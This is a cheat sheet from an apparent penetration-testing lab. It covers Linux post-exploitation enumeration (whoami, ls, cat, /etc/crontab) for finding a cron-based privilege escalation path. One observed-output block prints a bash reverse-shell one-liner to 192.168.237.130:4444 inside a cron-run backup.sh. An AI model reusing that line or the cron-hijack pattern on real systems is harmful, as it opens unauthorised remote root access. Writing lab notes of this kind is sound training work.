# Linux Enumeration Cheatsheet

## Overview

Quick reference for the Linux post-exploitation enumeration commands used
in this lab engagement to identify the privilege escalation path.

## Common Syntax

```bash
whoami
pwd
ls
cat <file>
```

## Useful Commands

```bash
# Confirm current user identity and location
whoami
pwd
ls

# Review a discovered script
cat backup.sh

# Review scheduled system-wide jobs
cat /etc/crontab
```

## Important Options

| File/Path | Description |
|---|---|
| `/etc/crontab` | System-wide cron table, includes an explicit user column per job |
| `/etc/cron.d/` | Additional drop-in cron job definitions |
| `/home/<user>/` | User home directories — worth checking for scripts, credentials, notes |

## Examples

**Command:**

```bash
whoami
pwd
ls
cat backup.sh
```

**Observed result:**

```text
grimmie
/home/grimmie
backup.sh
#!/bin/bash
bash -i >& /dev/tcp/192.168.237.130/4444 0>&1
```

**Command:**

```bash
cat /etc/crontab
```

**Observed result (relevant line):**

```text
* * * * * /home/grimmie/backup.sh
```

## Common Mistakes

- Skipping a look at `/etc/crontab` and `/etc/cron.d/` during initial
  post-exploitation enumeration — scheduled tasks are a very common
  privilege escalation vector.
- Overlooking scripts sitting in a user's home directory that may be
  referenced by privileged automation.

## References

- [GTFOBins](https://gtfobins.github.io/)

## Key Takeaways

- Basic identity commands (`whoami`, `pwd`, `ls`) should always be the
  first steps after landing any new shell.
- Reviewing scheduled tasks and their owning user is essential — a
  root-owned cron job pointing at a user-writable script is a direct
  privilege escalation path.
